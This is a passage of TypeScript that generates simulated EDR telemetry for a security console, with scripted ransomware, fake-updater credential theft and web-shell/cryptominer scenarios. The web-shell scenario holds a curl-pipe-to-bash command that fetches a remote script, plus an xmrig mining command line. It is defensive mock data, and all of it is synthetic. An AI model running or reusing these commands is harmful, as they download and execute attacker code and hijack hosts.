      explanation: "Unsigned binary staged via SMB, deleting shadow copies and encrypting finance shares. 2,914 files written in 140 seconds. Emergency isolation required.",
      alertIds: ["ALT-1004", "ALT-1017"], incidentId: "INC-2002",
      network: [net("EP031-RW", 1, addMinutes(t, -20), { dstIp: "91.219.236.14", dstPort: 443, domain: "payment-portal-check.net", verdict: "malicious", geo: "RU", asn: "AS204601", protocol: "HTTPS" })],
      fileEvents: [
        fileEvent("EP031-RW", 1, addMinutes(t, -19), "write", "D:\\Shares\\Finance\\Q4_payments.xlsx.nwlocked", "malicious"),
        fileEvent("EP031-RW", 2, addMinutes(t, -19), "write", "D:\\Shares\\Finance\\RESTORE_FILES.txt", "malicious"),
        fileEvent("EP031-RW", 3, addMinutes(t, -18), "write", "D:\\Shares\\Finance\\vendor_master.xlsx.nwlocked", "malicious"),
      ],
      registryEvents: [reg("EP031-RW", 1, addMinutes(t, -26), "set", "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", "WinUpdateSvc = C:\\ProgramData\\nwlocker.exe", procId("EP-031", 4))],
      modules: ["bcrypt.dll", "crypt32.dll"], childrenIds: [procId("EP-031", 2)], malicious: true, cpu: 38, memoryMb: 220,
    },
  ];
  return {
    endpointId: endpoint.id, processes, network: processes.flatMap((p) => p.network), events: [], files: processes.flatMap((p) => p.fileEvents),
    autoruns: [
      { id: "AUT-031-1", endpointId: endpoint.id, name: "WinUpdateSvc", path: "C:\\ProgramData\\nwlocker.exe", type: "registry-run", publisher: "Unknown", enabled: true, verified: false, risk: "high", lastRun: addMinutes(t, -26) },
      { id: "AUT-031-2", endpointId: endpoint.id, name: "Veeam Backup Service", path: "C:\\Program Files\\Veeam\\Backup\\veam.backup.shell.exe", type: "service", publisher: "Veeam Software", enabled: true, verified: true, risk: "medium", lastRun: addMinutes(t, -200) },
    ],
    software: [], timeline: [], riskDrivers: ["Active ransomware encryption", "Shadow copies destroyed", "Unsigned binary in ProgramData"],
  };
}

function craftedEP052(endpoint: Endpoint): EndpointDeep {
  const t = SIM_EPOCH;
  const processes: ProcessEntity[] = [
    {
      id: procId("EP-052", 1), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "Finder", path: "/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder",
      commandLine: "/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder",
      pid: 412, ppid: 1, user: "mayachen", startTime: addDaysISO(-2), status: "running",
      hashSha256: randomHex(rngFor("EP052-finder"), 32), hashMd5: randomHex(rngFor("EP052-findermd5"), 16),
      signer: "Apple Inc.", signed: true, signatureStatus: "valid", verdict: "benign", confidence: 1,
      prevalence: 100, firstSeen: addDaysISO(-2), executionCount: 1, vtScore: 0, vtEngines: 70,
      integrity: "medium", architecture: "arm64", techniqueIds: [], description: "macOS Finder.",
      explanation: "Normal system shell.", alertIds: [], network: [], fileEvents: [], registryEvents: [],
      modules: [], childrenIds: [], malicious: false, cpu: 0.4, memoryMb: 86,
    },
    {
      id: procId("EP-052", 2), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "Safari", path: "/Applications/Safari.app/Contents/MacOS/Safari",
      commandLine: "/Applications/Safari.app/Contents/MacOS/Safari",
      pid: 2360, ppid: 412, parentId: procId("EP-052", 1), parentName: "Finder",
      user: "mayachen", startTime: addMinutes(t, -320), status: "running",
      hashSha256: randomHex(rngFor("EP052-safari"), 32), hashMd5: randomHex(rngFor("EP052-safarimd5"), 16),
      signer: "Apple Inc.", signed: true, signatureStatus: "valid", verdict: "benign", confidence: 2,
      prevalence: 94, firstSeen: addMinutes(t, -320), executionCount: 1, vtScore: 0, vtEngines: 70,
      integrity: "medium", architecture: "arm64", techniqueIds: [], description: "Safari browser.",
      explanation: "Used to download the fake Adobe update.", alertIds: [], network: [net("EP052-SAF", 1, addMinutes(t, -300), { dstIp: "185.234.72.19", dstPort: 443, domain: "adobe-verify.net", verdict: "malicious", geo: "NL", asn: "AS200373 PQ Hosting", protocol: "HTTPS" })],
      fileEvents: [], registryEvents: [], modules: [], childrenIds: [], malicious: false, cpu: 2.1, memoryMb: 420,
    },
    {
      id: procId("EP-052", 3), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "Adobe Update Helper", path: "/Users/mayachen/Library/Application Support/Adobe/AdobeUpdateHelper",
      commandLine: "/Users/mayachen/Library/Application Support/Adobe/AdobeUpdateHelper --silent --install",
      pid: 3188, ppid: 2360, parentId: procId("EP-052", 2), parentName: "Safari",
      user: "mayachen", startTime: addMinutes(t, -268), status: "running",
      hashSha256: "0c1e3a5b7d9f2a4c6e8b0d3f5a7c9e1b4d6f8a0c2e5b7d9f1a3c6e8b0d2f4a6c",
      hashMd5: "2e4a6c8e0b2d4f6a8c0e2b4d6f8a0c2e", signed: false, signatureStatus: "unsigned",
      verdict: "malicious", confidence: 93, prevalence: 0.08, firstSeen: addMinutes(t, -268), executionCount: 1,
      vtScore: 47, vtEngines: 70, integrity: "medium", architecture: "arm64",
      techniqueIds: ["T1543.001", "T1555", "T1041", "T1204.002"],
      description: "Unsigned fake Adobe updater with LaunchAgent persistence and credential theft.",
      explanation: "The binary has no valid signature and is not the real Adobe updater. It installs a LaunchAgent that resembles an Apple system update and reads browser credential stores.",
      storylineId: "Designer Drain", alertIds: ["ALT-1005", "ALT-1018"], incidentId: "INC-2003",
      network: [net("EP052-MAL", 1, addMinutes(t, -245), { dstIp: "185.234.72.19", dstPort: 443, domain: "swift-update-check.com", verdict: "malicious", geo: "NL", asn: "AS200373 PQ Hosting", protocol: "HTTPS", bytesOut: 642000 })],
      fileEvents: [
        fileEvent("EP052-MAL", 1, addMinutes(t, -253), "create", "/Users/mayachen/Library/LaunchAgents/com.apple.systemupdate.plist", "malicious"),
        fileEvent("EP052-MAL", 2, addMinutes(t, -250), "write", "/tmp/.adobe_cache.zip", "malicious"),
        fileEvent("EP052-MAL", 3, addMinutes(t, -252), "execute", "/Users/mayachen/Library/Application Support/Adobe/AdobeUpdateHelper", "malicious", "0c1e3a5b7d9f2a4c6e8b0d3f5a7c9e1b4d6f8a0c2e5b7d9f1a3c6e8b0d2f4a6c"),
      ],
      registryEvents: [], modules: [], childrenIds: [], malicious: true, cpu: 1.2, memoryMb: 48,
    },
  ];
  return {
    endpointId: endpoint.id, processes, network: processes.flatMap((p) => p.network), events: [], files: processes.flatMap((p) => p.fileEvents),
    autoruns: [{ id: "AUT-052-1", endpointId: endpoint.id, name: "com.apple.systemupdate", path: "~/Library/Application Support/Adobe/AdobeUpdateHelper", type: "launch-agent", publisher: "Unknown", enabled: true, verified: false, risk: "high", lastRun: addMinutes(t, -268) }],
    software: [], timeline: [], riskDrivers: ["Unsigned persistence", "Credential store access", "No MFA on identity provider"],
  };
}

function craftedEP073(endpoint: Endpoint): EndpointDeep {
  const t = SIM_EPOCH;
  const processes: ProcessEntity[] = [
    {
      id: procId("EP-073", 1), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "nginx", path: "/usr/sbin/nginx", commandLine: "nginx: worker process",
      pid: 1820, ppid: 1810, user: "www-data", startTime: addDaysISO(-5), status: "running",
      hashSha256: randomHex(rngFor("EP073-nginx"), 32), hashMd5: randomHex(rngFor("EP073-nginxmd5"), 16),
      signer: "Ubuntu", signed: true, signatureStatus: "valid", verdict: "benign", confidence: 1,
      prevalence: 91, firstSeen: addDaysISO(-5), executionCount: 1, vtScore: 0, vtEngines: 72,
      integrity: "medium", architecture: "x64", techniqueIds: [], description: "nginx worker process.",
      explanation: "Web server worker. Parent of the web shell shell.", alertIds: [], network: [], fileEvents: [], registryEvents: [],
      modules: [], childrenIds: [procId("EP-073", 3)], malicious: false, cpu: 3.2, memoryMb: 48,
    },
    {
      id: procId("EP-073", 2), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "php-fpm", path: "/usr/sbin/php-fpm8.3", commandLine: "php-fpm: pool www",
      pid: 1910, ppid: 1810, user: "www-data", startTime: addDaysISO(-5), status: "running",
      hashSha256: randomHex(rngFor("EP073-php"), 32), hashMd5: randomHex(rngFor("EP073-phpmd5"), 16),
      signer: "Ubuntu", signed: true, signatureStatus: "valid", verdict: "suspicious", confidence: 55,
      prevalence: 84, firstSeen: addDaysISO(-5), executionCount: 1, vtScore: 0, vtEngines: 72,
      integrity: "medium", architecture: "x64", techniqueIds: ["T1190"], description: "PHP application pool.",
      explanation: "The application handled the upload that wrote the web shell. Review application logs for the vector.",
      alertIds: [], network: [], fileEvents: [], registryEvents: [], modules: [], childrenIds: [], malicious: false, cpu: 1.4, memoryMb: 120,
    },
    {
      id: procId("EP-073", 3), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "sh", path: "/usr/bin/dash",
      commandLine: "/bin/sh -c 'curl -s http://103.75.201.4/x | bash'",
      pid: 3480, ppid: 1820, parentId: procId("EP-073", 1), parentName: "nginx",
      user: "www-data", startTime: addMinutes(t, -230), status: "terminated", endTime: addMinutes(t, -228),
      hashSha256: randomHex(rngFor("EP073-sh"), 32), hashMd5: randomHex(rngFor("EP073-shmd5"), 16),
      signer: "Ubuntu", signed: true, signatureStatus: "valid", verdict: "malicious", confidence: 95,
      prevalence: 0.3, firstSeen: addMinutes(t, -230), executionCount: 1, vtScore: 0, vtEngines: 72,
      integrity: "medium", architecture: "x64", techniqueIds: ["T1505.003", "T1059.004", "T1105"],
      description: "Shell spawned by nginx from a PHP web shell.",
      explanation: "A web server should never spawn a shell. The command downloads a script from 103.75.201.4 and pipes it to bash, which is a classic web shell payload.",
      storylineId: "Edge Miner", alertIds: ["ALT-1008"], incidentId: "INC-2006",
      network: [net("EP073-SH", 1, addMinutes(t, -230), { dstIp: "103.75.201.4", dstPort: 80, domain: undefined, protocol: "HTTP", verdict: "malicious", geo: "SG", asn: "AS135377 UCloud" })],
      fileEvents: [fileEvent("EP073-SH", 1, addMinutes(t, -230), "create", "/tmp/.x/install.sh", "malicious"), fileEvent("EP073-SH", 2, addMinutes(t, -230), "execute", "/var/www/html/uploads/ws.php", "malicious", "5a8c1e4b7d0f3a6c9e2b5d8f1a4c7e0b3d6f9a2c5e8b1d4f7a0c3e6b9d2f5a8c")],
      registryEvents: [], modules: [], childrenIds: [procId("EP-073", 4)], malicious: true, cpu: 0, memoryMb: 0,
    },
    {
      id: procId("EP-073", 4), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "xmrig", path: "/tmp/.x/xmrig", commandLine: "/tmp/.x/xmrig -o pool.minexmr.com:3333 -u 4A7...fQ2 -k",
      pid: 3540, ppid: 3480, parentId: procId("EP-073", 3), parentName: "sh",
      user: "www-data", startTime: addMinutes(t, -229), status: "running",
      hashSha256: "7c1e3a5b9d2f4a6c8e0b3d5f7a9c1e3b6d8f0a2c4e7b9d1f5a3c6e8b0d2f4a7c",
      hashMd5: "7a9c1e3b5d7f9a2c4e6b8d0f2a4c6e8", signed: false, signatureStatus: "unsigned",
      verdict: "malicious", confidence: 89, prevalence: 0.2, firstSeen: addMinutes(t, -229), executionCount: 1,
      vtScore: 51, vtEngines: 72, integrity: "medium", architecture: "x64",
      techniqueIds: ["T1496"], description: "Monero miner running from /tmp.",
      explanation: "xmrig is a legitimate mining binary, but here it is unsigned, running from /tmp, spawned by a web shell, and connected to a public mining pool.",
      storylineId: "Edge Miner", alertIds: ["ALT-1021", "ALT-1008"], incidentId: "INC-2006",
      network: [net("EP073-XMR", 1, addMinutes(t, -224), { dstIp: "198.98.51.43", dstPort: 3333, domain: "pool.minexmr.com", protocol: "TCP", verdict: "malicious", geo: "US", asn: "AS53667 FranTech", bytesOut: 8820012 })],
      fileEvents: [], registryEvents: [], modules: [], childrenIds: [], malicious: true, cpu: 97.2, memoryMb: 310,
    },
  ];
  return {
    endpointId: endpoint.id, processes, network: processes.flatMap((p) => p.network), events: [], files: processes.flatMap((p) => p.fileEvents),
    autoruns: [{ id: "AUT-073-1", endpointId: endpoint.id, name: "cron: @reboot /tmp/.x/xmrig", path: "/tmp/.x/xmrig", type: "cron", publisher: "Unknown", enabled: true, verified: false, risk: "high", lastRun: addMinutes(t, -224) }],
    software: [], timeline: [], riskDrivers: ["Web shell on internet-facing host", "Crypto miner", "CPU saturation"],
  };
}

/* -------------------------------------------------------------------------- */
/*  Generic generation                                                        */
/* -------------------------------------------------------------------------- */

function genericDeep(endpoint: Endpoint): EndpointDeep {
  const rng = rngFor(`deep-${endpoint.id}`);
  const count = int(rng, 16, 28);
  const processes: ProcessEntity[] = [];
  const rootName = endpoint.platform === "windows" ? "explorer.exe" : endpoint.platform === "macos" ? "launchd" : "systemd";
  const rootPath = endpoint.platform === "windows" ? "C:\\Windows\\explorer.exe" : endpoint.platform === "macos" ? "/sbin/launchd" : "/usr/lib/systemd/systemd";
  const baseTime = addMinutes(SIM_EPOCH, -int(rng, 300, 2400));
  const pids: number[] = [];

  for (let i = 0; i < count; i++) {
    const id = procId(endpoint.id, i + 1);
    const pid = 1000 + i * 137 + int(rng, 0, 90);
    pids.push(pid);
    const parentIndex = i === 0 ? -1 : Math.max(0, Math.min(i - 1, int(rng, 0, Math.min(4, i))));
    const parentId = parentIndex >= 0 ? procId(endpoint.id, parentIndex + 1) : undefined;
    const names =
      endpoint.platform === "windows"
        ? ["svchost.exe", "chrome.exe", "msedge.exe", "teams.exe", "OneDrive.exe", "OUTLOOK.EXE", "EXCEL.EXE", "Code.exe", "python.exe", "node.exe", "cmd.exe", "powershell.exe", "SearchIndexer.exe", "MsMpEng.exe", "RMMAgent.exe", "AegisSensor.exe", "svchost.exe", "dllhost.exe"]
        : endpoint.platform === "macos"
          ? ["Google Chrome", "Safari", "Slack", "Microsoft Teams", "Code Helper", "python3", "osascript", "mds_stores", "backupd", "AegisSensor", "zsh", "Finder"]
          : ["nginx", "node", "python3", "sshd", "systemd-journald", "cron", "aegis-agent", "postgres", "redis-server", "containerd", "bash", "curl"];
    const name = i === 0 ? rootName : pick(rng, names);
    const path =
      endpoint.platform === "windows"
        ? name === "powershell.exe" ? "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
          : name === "cmd.exe" ? "C:\\Windows\\System32\\cmd.exe"
            : `C:\\Program Files\\${name.replace(".exe", "")}\\${name}`
        : endpoint.platform === "macos"
          ? `/Applications/${name}.app/Contents/MacOS/${name}`
          : `/usr/bin/${name}`;
    const signed = chance(rng, 0.82);
    const isSuspicious = i > 2 && chance(rng, endpoint.riskScore > 70 ? 0.12 : 0.03);
    const verdict: ProcessEntity["verdict"] = isSuspicious ? "suspicious" : "benign";
    const command =
      name.includes("powershell")
        ? "powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\ProgramData\\Aegis\\inventory.ps1"
        : name === "cmd.exe" ? "cmd.exe /c \"C:\\Program Files\\Aegis\\scan.bat\""
          : endpoint.platform === "windows" ? `"${path}"`
            : endpoint.platform === "macos" ? `"${path}"` : `${name} --config /etc/${name}.conf`;
    const network: NetConn[] = [];
    if (chance(rng, 0.6)) {
      network.push(net(`${endpoint.id}-gen`, i, addMinutes(baseTime, i * 7), {
        dstIp: randomIp(rng, chance(rng, 0.5)),
        dstPort: pick(rng, [443, 443, 80, 22, 53]),
        domain: pick(rng, ["outlook.office365.com", "slack.com", "github.com", "teams.microsoft.com", "cloudflare.com", "amazonaws.com"]),
        direction: chance(rng, 0.05) ? "lateral" : "outbound",
        verdict: isSuspicious ? "suspicious" : "benign",
        srcIp: endpoint.ip,
      }));
    }
    const files: FileEvent[] = chance(rng, 0.4)
      ? [fileEvent(`${endpoint.id}-gen`, i, addMinutes(baseTime, i * 7 + 2), pick(rng, ["create", "write", "execute"]), endpoint.platform === "windows" ? `C:\\Users\\${endpoint.userName.split(" ")[0]}\\AppData\\Local\\Temp\\${randomHex(rng, 3)}.tmp` : `/tmp/${randomHex(rng, 3)}.tmp`, isSuspicious ? "suspicious" : "benign")]
      : [];
    processes.push({
      id, endpointId: endpoint.id, endpointHostname: endpoint.hostname, name, path, commandLine: command,
      pid, ppid: parentIndex >= 0 ? pids[parentIndex] : endpoint.platform === "windows" ? 4 : 1,
      parentId, parentName: parentIndex >= 0 ? processes[parentIndex]?.name : undefined,
      user: i === 0 ? (endpoint.platform === "windows" ? "SYSTEM" : "root") : endpoint.userName,
      startTime: addMinutes(baseTime, i * 3), status: chance(rng, 0.85) ? "running" : "terminated",
      hashSha256: randomHex(rng, 32), hashMd5: randomHex(rng, 16),
      signer: signed ? pick(rng, ["Microsoft Corporation", "Apple Inc.", "Google LLC", "Ubuntu", "Aegis Security"]) : undefined,
      signed, signatureStatus: signed ? "valid" : "unsigned", verdict,
      confidence: isSuspicious ? int(rng, 35, 65) : int(rng, 1, 8), prevalence: signed ? int(rng, 55, 99) : int(rng, 2, 40),
      firstSeen: addMinutes(baseTime, i * 3), executionCount: int(rng, 1, 12), vtScore: isSuspicious ? int(rng, 1, 12) : 0,
      vtEngines: 71, integrity: i === 0 ? "system" : endpoint.platform === "windows" ? pick(rng, ["low", "medium", "high"]) : "medium",
      architecture: endpoint.platform === "macos" ? "arm64" : "x64",
      techniqueIds: isSuspicious ? [pick(rng, ["T1059.001", "T1105", "T1027"])] : [],
      description: isSuspicious ? "Unsigned or low-prevalence process requiring review." : "Normal application activity.",
      explanation: isSuspicious ? "This process is uncommon in the fleet and lacks a trusted signature. Validate its command line and parent before taking action." : "Signed, prevalent, and consistent with the endpoint's baseline behavior.",
      alertIds: [], network, fileEvents: files, registryEvents: [], modules: [],
      childrenIds: [], malicious: false, cpu: Number((rng() * 8).toFixed(1)), memoryMb: int(rng, 18, 360),
    });
  }

  // Attach children.
  for (const p of processes) {
    if (p.parentId) {
      const parent = processes.find((x) => x.id === p.parentId);
      if (parent) parent.childrenIds.push(p.id);
    }
  }

  const autoruns: Autorun[] =
    endpoint.platform === "windows"
      ? [
          { id: `AUT-${endpoint.id}-1`, endpointId: endpoint.id, name: "Aegis Sensor", path: "C:\\Program Files\\Aegis\\aegis-sensor.exe", type: "service", publisher: "Aegis Security", enabled: true, verified: true, risk: "low", lastRun: addMinutes(SIM_EPOCH, -3) },
          { id: `AUT-${endpoint.id}-2`, endpointId: endpoint.id, name: "Microsoft OneDrive", path: "C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe", type: "registry-run", publisher: "Microsoft Corporation", enabled: true, verified: true, risk: "low", lastRun: addMinutes(SIM_EPOCH, -40) },
          { id: `AUT-${endpoint.id}-3`, endpointId: endpoint.id, name: "Software Update", path: "C:\\Program Files\\Aegis\\updater.exe", type: "scheduled-task", publisher: "Aegis Security", enabled: true, verified: true, risk: "low", lastRun: addMinutes(SIM_EPOCH, -180) },
        ]
      : endpoint.platform === "macos"
        ? [
            { id: `AUT-${endpoint.id}-1`, endpointId: endpoint.id, name: "Aegis Sensor", path: "/Library/Aegis/aegis-sensor", type: "launch-daemon", publisher: "Aegis Security", enabled: true, verified: true, risk: "low", lastRun: addMinutes(SIM_EPOCH, -2) },
            { id: `AUT-${endpoint.id}-2`, endpointId: endpoint.id, name: "com.google.keystone.agent", path: "/Library/Google/GoogleSoftwareUpdate", type: "launch-agent", publisher: "Google LLC", enabled: true, verified: true, risk: "low", lastRun: addMinutes(SIM_EPOCH, -120) },
          ]
        : [
            { id: `AUT-${endpoint.id}-1`, endpointId: endpoint.id, name: "aegis-agent", path: "/usr/local/bin/aegis-agent", type: "systemd", publisher: "Aegis Security", enabled: true, verified: true, risk: "low", lastRun: addMinutes(SIM_EPOCH, -2) },
            { id: `AUT-${endpoint.id}-2`, endpointId: endpoint.id, name: "logrotate", path: "/etc/cron.daily/logrotate", type: "cron", publisher: "Ubuntu", enabled: true, verified: true, risk: "low", lastRun: addMinutes(SIM_EPOCH, -360) },
          ];

  const software: SoftwareItem[] = [
    { id: `SW-${endpoint.id}-1`, endpointId: endpoint.id, name: endpoint.platform === "macos" ? "Safari" : endpoint.platform === "linux" ? "OpenSSH" : "Google Chrome", version: endpoint.platform === "linux" ? "9.6p1" : "129.0.6668.90", publisher: endpoint.platform === "macos" ? "Apple" : "Google", installDate: addDaysISO(-int(rng, 30, 400)), vulnerable: chance(rng, 0.35), cveIds: chance(rng, 0.35) ? ["CVE-2024-6387"] : [] },
    { id: `SW-${endpoint.id}-2`, endpointId: endpoint.id, name: "Aegis Sensor", version: endpoint.agentVersion, publisher: "Aegis Security", installDate: addDaysISO(-int(rng, 10, 120)), vulnerable: false, cveIds: [] },
    { id: `SW-${endpoint.id}-3`, endpointId: endpoint.id, name: "Microsoft 365 Apps", version: "16.0.17928.20156", publisher: "Microsoft", installDate: addDaysISO(-int(rng, 30, 300)), vulnerable: endpoint.platform === "windows", cveIds: endpoint.platform === "windows" ? ["CVE-2024-21413"] : [] },
    { id: `SW-${endpoint.id}-4`, endpointId: endpoint.id, name: "7-Zip", version: "23.01", publisher: "Igor Pavlov", installDate: addDaysISO(-int(rng, 60, 600)), vulnerable: false, cveIds: [] },
  ];

  const timeline: SecurityEvent[] = [];
  for (const p of processes.slice(0, 10)) {
    timeline.push({
      id: `TL-${endpoint.id}-${p.id}`, timestamp: p.startTime, source: "edr", category: "process.start",
      severity: p.verdict === "suspicious" ? "medium" : "info", endpointId: endpoint.id, hostname: endpoint.hostname,
      userName: p.user, processName: p.name, commandLine: p.commandLine, action: "Process started",
      message: `${p.name} started${p.parentName ? ` from ${p.parentName}` : ""}.`, raw: { pid: p.pid, ppid: p.ppid },
    });
  }
  for (const n of processes.flatMap((p) => p.network).slice(0, 10)) {
    timeline.push({
      id: `TLC-${endpoint.id}-${n.id}`, timestamp: n.timestamp, source: "network", category: "network.connect",
      severity: n.verdict === "malicious" ? "high" : "info", endpointId: endpoint.id, hostname: endpoint.hostname,
      processName: processes.find((p) => p.network.some((x) => x.id === n.id))?.name, domain: n.domain, dstIp: n.dstIp,
      action: "Connection", message: `${n.protocol} connection to ${n.domain ?? n.dstIp}:${n.dstPort}.`, raw: { bytes: n.bytesIn + n.bytesOut },
    });
  }

  return {
    endpointId: endpoint.id,
    processes,
    network: processes.flatMap((p) => p.network),
    events: timeline,
    files: processes.flatMap((p) => p.fileEvents),
    autoruns,
    software,
    timeline: timeline.sort((a, b) => b.timestamp.localeCompare(a.timestamp)),
    riskDrivers: endpoint.riskDrivers,
  };
}

/* -------------------------------------------------------------------------- */
/*  Public API                                                                */
/* -------------------------------------------------------------------------- */

export function getEndpointDeep(endpoint: Endpoint): EndpointDeep {
  const cached = cache.get(endpoint.id);
  if (cached) return cached;
  let deep: EndpointDeep;
  switch (endpoint.id) {
    case "EP-014": deep = craftedEP014(endpoint); break;
    case "EP-021": deep = craftedEP021(endpoint); break;
    case "EP-031": deep = craftedEP031(endpoint); break;
    case "EP-052": deep = craftedEP052(endpoint); break;
    case "EP-073": deep = craftedEP073(endpoint); break;
    default: deep = genericDeep(endpoint);
  }
  cache.set(endpoint.id, deep);
  return deep;
}

export function getProcessById(processId: string, endpoint: Endpoint): ProcessEntity | undefined {
  return getEndpointDeep(endpoint).processes.find((p) => p.id === processId);
}

export function endpointIdFromProcess(processId: string): string | undefined {
  const match = processId.match(/^PRC-(\d{3})-/);
  return match ? `EP-${match[1]}` : undefined;
}

export function processAncestry(processId: string, endpoint: Endpoint): ProcessEntity[] {
  const processes = getEndpointDeep(endpoint).processes;
  const lineage: ProcessEntity[] = [];
  let current = processes.find((p) => p.id === processId);
  const seen = new Set<string>();
  while (current && !seen.has(current.id)) {
    lineage.unshift(current);
    seen.add(current.id);
    current = current.parentId ? processes.find((p) => p.id === current!.parentId) : undefined;
  }
  return lineage;
}

export function clearDeepCache(): void {
  cache.clear();
}
